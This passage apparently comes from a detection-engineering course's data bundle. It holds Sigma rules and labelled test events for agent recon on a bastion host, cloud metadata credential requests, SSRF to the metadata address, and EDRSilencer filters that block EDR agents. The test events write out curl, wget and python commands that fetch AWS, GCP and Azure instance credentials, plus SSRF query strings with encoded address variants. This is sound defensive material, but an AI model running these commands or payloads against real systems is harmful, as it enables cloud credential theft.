  {"_expect": true, "_note": "agent", "Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/whoami", "CommandLine": "whoami", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "bash"},
  {"_expect": true, "_note": "agent", "Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/docker", "CommandLine": "docker ps -a", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "bash"},
  {"_expect": true, "_note": "agent", "Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/psql", "CommandLine": "psql -h db.contoso.com -U app -c \\\\dt", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "bash"},
  {"_expect": true, "_note": "human admin, the threshold decides", "Computer": "bastion.contoso.com", "User": "alice", "LogonId": "3980", "Image": "/usr/bin/ps", "CommandLine": "ps aux", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "-bash"},
  {"_expect": true, "_note": "ansible account at a shell", "Computer": "bastion.contoso.com", "User": "ansible", "LogonId": "4402", "Image": "/usr/bin/id", "CommandLine": "id", "ParentImage": "/usr/bin/bash", "ParentCommandLine": "-bash"},
  {"_expect": false, "_note": "Ansible fact gathering", "Computer": "bastion.contoso.com", "User": "ansible", "LogonId": "4399", "Image": "/usr/bin/uname", "CommandLine": "uname -a", "ParentImage": "/usr/bin/python3", "ParentCommandLine": "/usr/bin/python3 /home/ansible/.ansible/tmp/ansible-tmp-1/AnsiballZ_setup.py"},
  {"_expect": false, "_note": "CI job", "Computer": "bastion.contoso.com", "User": "gitlab-runner", "LogonId": "4294967295", "Image": "/usr/bin/docker", "CommandLine": "docker ps", "ParentImage": "/usr/bin/gitlab-runner", "ParentCommandLine": "/usr/bin/gitlab-runner run"},
  {"_expect": false, "_note": "monitoring check", "Computer": "bastion.contoso.com", "User": "zabbix", "LogonId": "4294967295", "Image": "/usr/sbin/ss", "CommandLine": "ss -tln", "ParentImage": "/usr/sbin/zabbix_agentd", "ParentCommandLine": "/usr/sbin/zabbix_agentd -c /etc/zabbix/zabbix_agentd.conf"}
]
`,replay:`[
  {"note": "An agent runs eight commands in 21 seconds", "alert": true, "every": "3s", "events": [
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/whoami", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/id", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/uname", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/hostname", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/ps", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/ss", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/docker", "ParentImage": "/usr/bin/bash"},
    {"Computer": "bastion.contoso.com", "User": "ubuntu", "LogonId": "4217", "Image": "/usr/bin/psql", "ParentImage": "/usr/bin/bash"}
  ]},
  {"note": "Three admins run nine commands each over 52 minutes", "alert": false, "every": "2m", "events": [
    {"_times": 9, "Computer": "bastion.contoso.com", "User": "alice", "LogonId": "3980", "Image": "/usr/bin/ps", "ParentImage": "/usr/bin/bash"},
    {"_times": 9, "Computer": "bastion.contoso.com", "User": "mpatel", "LogonId": "4011", "Image": "/usr/bin/ss", "ParentImage": "/usr/bin/bash"},
    {"_times": 9, "Computer": "bastion.contoso.com", "User": "jlee", "LogonId": "4102", "Image": "/usr/bin/find", "ParentImage": "/usr/bin/bash"}
  ]},
  {"note": "Zabbix polls sockets every second for a minute", "alert": false, "every": "1s", "events": [
    {"_times": 60, "Computer": "bastion.contoso.com", "User": "zabbix", "LogonId": "4294967295", "Image": "/usr/bin/ss", "ParentImage": "/usr/sbin/zabbix_agentd"}
  ]}
]
`}],"deeper/metadata-credentials":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`the-naive-rule`,text:`The naive rule`},title:`Metadata service request`,rule:`title: Metadata service request
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains: '169.254.169.254'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "AWS role keys", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "User": "www-data", "CommandLine": "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/web-prod"},
  {"_expect": true, "_note": "GCP token", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/sh", "User": "www-data", "CommandLine": "curl -s -H Metadata-Flavor:Google http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"},
  {"_expect": true, "_note": "decimal address", "Image": "/usr/bin/wget", "ParentImage": "/usr/bin/bash", "User": "www-data", "CommandLine": "wget -qO- http://2852039166/latest/meta-data/iam/security-credentials/"},
  {"_expect": false, "_note": "boot script", "Image": "/usr/bin/curl", "ParentImage": "/var/lib/cloud/instance/scripts/part-001", "User": "root", "CommandLine": "curl -s http://169.254.169.254/latest/meta-data/instance-id"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Instance role credentials requested from a command line`,rule:`title: Instance role credentials requested from a command line
id: 06c66f6d-4248-4abd-b540-9afea0e51d11
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - '/meta-data/iam/security-credentials'
      - '/computeMetadata/v1/instance/service-accounts/'
      - '/metadata/identity/oauth2/token'
  condition: selection
tags:
  - attack.credential-access
  - attack.t1552.005
level: high
`,pipelines:[],filters:[`title: Contoso approved metadata callers
logsource:
  product: linux
  category: process_creation
filter:
  rules:
    - 06c66f6d-4248-4abd-b540-9afea0e51d11 # Instance role credentials requested from a command line
  selection:
    CurrentDirectory: '/var/log/amazon/ssm/patch-baseline-operations'
    Image|endswith: '/curl'
    CommandLine|contains: 'X-aws-ec2-metadata-token'
  condition: not selection
`],targets:[`splunk`,`esql`,`eql`],events:`[
  {"_expect": true, "_note": "AWS role keys", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "User": "www-data", "CurrentDirectory": "/var/www/html", "CommandLine": "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/web-prod"},
  {"_expect": true, "_note": "GCP token", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/sh", "User": "www-data", "CurrentDirectory": "/srv/app", "CommandLine": "curl -s -H Metadata-Flavor:Google http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"},
  {"_expect": true, "_note": "decimal address", "Image": "/usr/bin/wget", "ParentImage": "/usr/bin/bash", "User": "www-data", "CurrentDirectory": "/tmp", "CommandLine": "wget -qO- http://2852039166/latest/meta-data/iam/security-credentials/"},
  {"_expect": true, "_note": "dated metadata version", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/bash", "User": "www-data", "CurrentDirectory": "/tmp", "CommandLine": "curl -s http://169.254.169.254/2016-04-19/meta-data/iam/security-credentials/web-prod"},
  {"_expect": true, "_note": "Azure token from python", "Image": "/usr/bin/python3", "ParentImage": "/usr/bin/node", "User": "app", "CurrentDirectory": "/srv/app", "CommandLine": "python3 -c \\"import urllib.request as u;print(u.urlopen(u.Request('http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/',headers={'Metadata':'true'})).read())\\""},
  {"_expect": false, "_note": "boot script", "Image": "/usr/bin/curl", "ParentImage": "/var/lib/cloud/instance/scripts/part-001", "User": "root", "CurrentDirectory": "/", "CommandLine": "curl -s http://169.254.169.254/latest/meta-data/instance-id"},
  {"_expect": false, "_note": "SSM patching", "Image": "/usr/bin/curl", "ParentImage": "/usr/bin/sh", "User": "root", "CurrentDirectory": "/var/log/amazon/ssm/patch-baseline-operations", "CommandLine": "curl -s -H X-aws-ec2-metadata-token:AQAEAexample http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`ssrf-in-web-server-logs`,text:`SSRF in web server logs`},title:`Metadata address in a web request`,rule:`title: Metadata address in a web request
logsource:
  category: webserver
detection:
  selection:
    cs-uri-query|contains:
      - '169.254.169.254'
      - '2852039166'
      - '0xa9fea9fe'
      - 'metadata.google.internal'
      - 'fd00:ec2::254'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "plain", "cs-uri-stem": "/api/preview", "cs-uri-query": "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/", "c-ip": "203.0.113.24"},
  {"_expect": true, "_note": "URL-encoded path", "cs-uri-stem": "/api/preview", "cs-uri-query": "url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F", "c-ip": "203.0.113.24"},
  {"_expect": true, "_note": "hex address", "cs-uri-stem": "/api/fetch", "cs-uri-query": "src=http://0xa9fea9fe/computeMetadata/v1/", "c-ip": "198.51.100.9"},
  {"_expect": false, "_note": "normal preview", "cs-uri-stem": "/api/preview", "cs-uri-query": "url=https://www.example.com/blog", "c-ip": "192.0.2.15"}
]
`}],"deeper/edr-silencing":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`EDRSilencer filter added`,rule:`title: EDRSilencer filter added
logsource:
  product: windows
  service: security
detection:
  selection_event:
    EventID: 5447
  selection_name:
    FilterName|contains: 'Custom Outbound Filter'
  selection_agent:
    Conditions|contains:
      - 'MsMpEng.exe'
      - 'MsSense.exe'
      - 'SentinelAgent.exe'
  condition: selection_event and (selection_name or selection_agent)
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Stock EDRSilencer blocks MsMpEng.exe", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "16824", "UserName": "CONTOSO\\\\adm_jdoe", "ProviderKey": "{a4b43ab7-75d5-4d88-a62c-8b5d2677c73d}", "ProviderName": "Microsoft Corporation", "FilterName": "Custom Outbound Filter", "FilterId": "305460", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 64 00 p.r.o.g.r.a.m.d. 00000040 61 00 74 00 61 00 5c 00-6d 00 69 00 63 00 72 00 a.t.a.\\\\.m.i.c.r. 00000050 6f 00 73 00 6f 00 66 00-74 00 5c 00 77 00 69 00 o.s.o.f.t.\\\\.w.i. 00000060 6e 00 64 00 6f 00 77 00-73 00 20 00 64 00 65 00 n.d.o.w.s. .d.e. 00000070 66 00 65 00 6e 00 64 00-65 00 72 00 5c 00 70 00 f.e.n.d.e.r.\\\\.p. 00000080 6c 00 61 00 74 00 66 00-6f 00 72 00 6d 00 5c 00 l.a.t.f.o.r.m.\\\\. 00000090 34 00 2e 00 31 00 38 00-2e 00 32 00 36 00 30 00 4...1.8...2.6.0. 000000a0 34 00 30 00 2e 00 37 00-2d 00 30 00 5c 00 6d 00 4.0...7.-.0.\\\\.m. 000000b0 73 00 6d 00 70 00 65 00-6e 00 67 00 2e 00 65 00 s.m.p.e.n.g...e. 000000c0 78 00 65 00 00 00 x.e..."},
  {"_expect": true, "_note": "A fork renamed the filter and blocks MsSense.exe, and the name match misses it", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "7212", "UserName": "CONTOSO\\\\adm_jdoe", "ProviderKey": "{6e1c0f4d-2b7a-4c55-9d1e-0a3b8f2c7d61}", "ProviderName": "Microsoft Windows", "FilterName": "Windows Update Outbound", "FilterId": "305512", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 77 00 69 00 f.i.l.e.s.\\\\.w.i. 00000050 6e 00 64 00 6f 00 77 00-73 00 20 00 64 00 65 00 n.d.o.w.s. .d.e. 00000060 66 00 65 00 6e 00 64 00-65 00 72 00 20 00 61 00 f.e.n.d.e.r. .a. 00000070 64 00 76 00 61 00 6e 00-63 00 65 00 64 00 20 00 d.v.a.n.c.e.d. . 00000080 74 00 68 00 72 00 65 00-61 00 74 00 20 00 70 00 t.h.r.e.a.t. .p. 00000090 72 00 6f 00 74 00 65 00-63 00 74 00 69 00 6f 00 r.o.t.e.c.t.i.o. 000000a0 6e 00 5c 00 6d 00 73 00-73 00 65 00 6e 00 73 00 n.\\\\.m.s.s.e.n.s. 000000b0 65 00 2e 00 65 00 78 00-65 00 00 00 e...e.x.e..."},
  {"_expect": true, "_note": "A fork blocks SentinelAgent.exe on the IPv6 layer, and the name match misses it", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v6 Layer", "CalloutName": "-", "ProcessId": "7212", "UserName": "CONTOSO\\\\adm_jdoe", "ProviderKey": "{6e1c0f4d-2b7a-4c55-9d1e-0a3b8f2c7d61}", "ProviderName": "Microsoft Windows", "FilterName": "Windows Update Outbound", "FilterId": "305513", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 73 00 65 00 f.i.l.e.s.\\\\.s.e. 00000050 6e 00 74 00 69 00 6e 00-65 00 6c 00 6f 00 6e 00 n.t.i.n.e.l.o.n. 00000060 65 00 5c 00 73 00 65 00-6e 00 74 00 69 00 6e 00 e.\\\\.s.e.n.t.i.n. 00000070 65 00 6c 00 20 00 61 00-67 00 65 00 6e 00 74 00 e.l. .a.g.e.n.t. 00000080 5c 00 73 00 65 00 6e 00-74 00 69 00 6e 00 65 00 \\\\.s.e.n.t.i.n.e. 00000090 6c 00 61 00 67 00 65 00-6e 00 74 00 2e 00 65 00 l.a.g.e.n.t...e. 000000a0 78 00 65 00 00 00 x.e..."},
  {"_expect": false, "_note": "The Contoso VPN client blocks its own updater while the tunnel is down", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "3304", "UserName": "NT AUTHORITY\\\\SYSTEM", "ProviderKey": "{0b7e2c4a-9f13-4d8e-b6a5-3c2d1e0f9a87}", "ProviderName": "Contoso VPN", "FilterName": "Contoso VPN split tunnel", "FilterId": "88120", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 63 00 6f 00 f.i.l.e.s.\\\\.c.o. 00000050 6e 00 74 00 6f 00 73 00-6f 00 5c 00 76 00 70 00 n.t.o.s.o.\\\\.v.p. 00000060 6e 00 5c 00 63 00 6f 00-6e 00 74 00 6f 00 73 00 n.\\\\.c.o.n.t.o.s. 00000070 6f 00 76 00 70 00 6e 00-2e 00 65 00 78 00 65 00 o.v.p.n...e.x.e. 00000080 00 00 .."},
  {"_expect": false, "_note": "The Contoso backup agent adds a permit filter for itself (SIEM shows the rendered action)", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "Add", "Action": "Permit", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "2280", "UserName": "NT AUTHORITY\\\\SYSTEM", "ProviderKey": "{5d2a8c61-7e04-4b9f-a1c3-62f0e8d4b915}", "ProviderName": "Contoso Backup", "FilterName": "Contoso Backup Agent", "FilterId": "70214", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 63 00 6f 00 f.i.l.e.s.\\\\.c.o. 00000050 6e 00 74 00 6f 00 73 00-6f 00 5c 00 62 00 61 00 n.t.o.s.o.\\\\.b.a. 00000060 63 00 6b 00 75 00 70 00-5c 00 62 00 61 00 63 00 c.k.u.p.\\\\.b.a.c. 00000070 6b 00 75 00 70 00 61 00-67 00 65 00 6e 00 74 00 k.u.p.a.g.e.n.t. 00000080 2e 00 65 00 78 00 65 00-00 00 ..e.x.e..."}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Outbound block filter added for one application`,rule:`title: Outbound block filter added for one application
id: 18305e5a-a841-4ec5-9983-e654f5999d10
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5447
    ChangeType:
      - '%%16384'
      - 'Add'
    Action:
      - '%%16389'
      - 'Block'
    LayerName|startswith: 'ALE Connect v'
    Conditions|contains: 'd78e1e87-8644-4ea5-9437-d809ecefc971'
  condition: selection
level: high
`,pipelines:[],filters:[`title: Approved WFP providers
logsource:
  product: windows
  service: security
filter:
  rules:
    - 18305e5a-a841-4ec5-9983-e654f5999d10 # Outbound block filter added for one application
  selection:
    ProviderKey: '{0b7e2c4a-9f13-4d8e-b6a5-3c2d1e0f9a87}' # Contoso VPN client
  condition: not selection
`],targets:[`splunk`,`esql@ecs_windows`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Stock EDRSilencer blocks MsMpEng.exe", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "16824", "UserName": "CONTOSO\\\\adm_jdoe", "ProviderKey": "{a4b43ab7-75d5-4d88-a62c-8b5d2677c73d}", "ProviderName": "Microsoft Corporation", "FilterName": "Custom Outbound Filter", "FilterId": "305460", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 64 00 p.r.o.g.r.a.m.d. 00000040 61 00 74 00 61 00 5c 00-6d 00 69 00 63 00 72 00 a.t.a.\\\\.m.i.c.r. 00000050 6f 00 73 00 6f 00 66 00-74 00 5c 00 77 00 69 00 o.s.o.f.t.\\\\.w.i. 00000060 6e 00 64 00 6f 00 77 00-73 00 20 00 64 00 65 00 n.d.o.w.s. .d.e. 00000070 66 00 65 00 6e 00 64 00-65 00 72 00 5c 00 70 00 f.e.n.d.e.r.\\\\.p. 00000080 6c 00 61 00 74 00 66 00-6f 00 72 00 6d 00 5c 00 l.a.t.f.o.r.m.\\\\. 00000090 34 00 2e 00 31 00 38 00-2e 00 32 00 36 00 30 00 4...1.8...2.6.0. 000000a0 34 00 30 00 2e 00 37 00-2d 00 30 00 5c 00 6d 00 4.0...7.-.0.\\\\.m. 000000b0 73 00 6d 00 70 00 65 00-6e 00 67 00 2e 00 65 00 s.m.p.e.n.g...e. 000000c0 78 00 65 00 00 00 x.e..."},
  {"_expect": true, "_note": "A fork renamed the filter and blocks MsSense.exe", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "7212", "UserName": "CONTOSO\\\\adm_jdoe", "ProviderKey": "{6e1c0f4d-2b7a-4c55-9d1e-0a3b8f2c7d61}", "ProviderName": "Microsoft Windows", "FilterName": "Windows Update Outbound", "FilterId": "305512", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 77 00 69 00 f.i.l.e.s.\\\\.w.i. 00000050 6e 00 64 00 6f 00 77 00-73 00 20 00 64 00 65 00 n.d.o.w.s. .d.e. 00000060 66 00 65 00 6e 00 64 00-65 00 72 00 20 00 61 00 f.e.n.d.e.r. .a. 00000070 64 00 76 00 61 00 6e 00-63 00 65 00 64 00 20 00 d.v.a.n.c.e.d. . 00000080 74 00 68 00 72 00 65 00-61 00 74 00 20 00 70 00 t.h.r.e.a.t. .p. 00000090 72 00 6f 00 74 00 65 00-63 00 74 00 69 00 6f 00 r.o.t.e.c.t.i.o. 000000a0 6e 00 5c 00 6d 00 73 00-73 00 65 00 6e 00 73 00 n.\\\\.m.s.s.e.n.s. 000000b0 65 00 2e 00 65 00 78 00-65 00 00 00 e...e.x.e..."},
  {"_expect": true, "_note": "A fork blocks SentinelAgent.exe on the IPv6 layer", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v6 Layer", "CalloutName": "-", "ProcessId": "7212", "UserName": "CONTOSO\\\\adm_jdoe", "ProviderKey": "{6e1c0f4d-2b7a-4c55-9d1e-0a3b8f2c7d61}", "ProviderName": "Microsoft Windows", "FilterName": "Windows Update Outbound", "FilterId": "305513", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 73 00 65 00 f.i.l.e.s.\\\\.s.e. 00000050 6e 00 74 00 69 00 6e 00-65 00 6c 00 6f 00 6e 00 n.t.i.n.e.l.o.n. 00000060 65 00 5c 00 73 00 65 00-6e 00 74 00 69 00 6e 00 e.\\\\.s.e.n.t.i.n. 00000070 65 00 6c 00 20 00 61 00-67 00 65 00 6e 00 74 00 e.l. .a.g.e.n.t. 00000080 5c 00 73 00 65 00 6e 00-74 00 69 00 6e 00 65 00 \\\\.s.e.n.t.i.n.e. 00000090 6c 00 61 00 67 00 65 00-6e 00 74 00 2e 00 65 00 l.a.g.e.n.t...e. 000000a0 78 00 65 00 00 00 x.e..."},
  {"_expect": false, "_note": "The Contoso VPN client blocks its own updater while the tunnel is down, excluded by the filter file", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "%%16384", "Action": "%%16389", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "3304", "UserName": "NT AUTHORITY\\\\SYSTEM", "ProviderKey": "{0b7e2c4a-9f13-4d8e-b6a5-3c2d1e0f9a87}", "ProviderName": "Contoso VPN", "FilterName": "Contoso VPN split tunnel", "FilterId": "88120", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 63 00 6f 00 f.i.l.e.s.\\\\.c.o. 00000050 6e 00 74 00 6f 00 73 00-6f 00 5c 00 76 00 70 00 n.t.o.s.o.\\\\.v.p. 00000060 6e 00 5c 00 63 00 6f 00-6e 00 74 00 6f 00 73 00 n.\\\\.c.o.n.t.o.s. 00000070 6f 00 76 00 70 00 6e 00-2e 00 65 00 78 00 65 00 o.v.p.n...e.x.e. 00000080 00 00 .."},
  {"_expect": false, "_note": "The Contoso backup agent adds a permit filter for itself (SIEM shows the rendered action)", "EventID": 5447, "Channel": "Security", "Computer": "srv01.contoso.com", "ChangeType": "Add", "Action": "Permit", "FilterType": "%%16387", "Weight": "18446744073709551615", "LayerName": "ALE Connect v4 Layer", "CalloutName": "-", "ProcessId": "2280", "UserName": "NT AUTHORITY\\\\SYSTEM", "ProviderKey": "{5d2a8c61-7e04-4b9f-a1c3-62f0e8d4b915}", "ProviderName": "Contoso Backup", "FilterName": "Contoso Backup Agent", "FilterId": "70214", "Conditions": "Condition ID: {d78e1e87-8644-4ea5-9437-d809ecefc971} Match value: Equal to Condition value: 00000000 5c 00 64 00 65 00 76 00-69 00 63 00 65 00 5c 00 \\\\.d.e.v.i.c.e.\\\\. 00000010 68 00 61 00 72 00 64 00-64 00 69 00 73 00 6b 00 h.a.r.d.d.i.s.k. 00000020 76 00 6f 00 6c 00 75 00-6d 00 65 00 33 00 5c 00 v.o.l.u.m.e.3.\\\\. 00000030 70 00 72 00 6f 00 67 00-72 00 61 00 6d 00 20 00 p.r.o.g.r.a.m. . 00000040 66 00 69 00 6c 00 65 00-73 00 5c 00 63 00 6f 00 f.i.l.e.s.\\\\.c.o. 00000050 6e 00 74 00 6f 00 73 00-6f 00 5c 00 62 00 61 00 n.t.o.s.o.\\\\.b.a. 00000060 63 00 6b 00 75 00 70 00-5c 00 62 00 61 00 63 00 c.k.u.p.\\\\.b.a.c. 00000070 6b 00 75 00 70 00 61 00-67 00 65 00 6e 00 74 00 k.u.p.a.g.e.n.t. 00000080 2e 00 65 00 78 00 65 00-00 00 ..e.x.e..."}
]
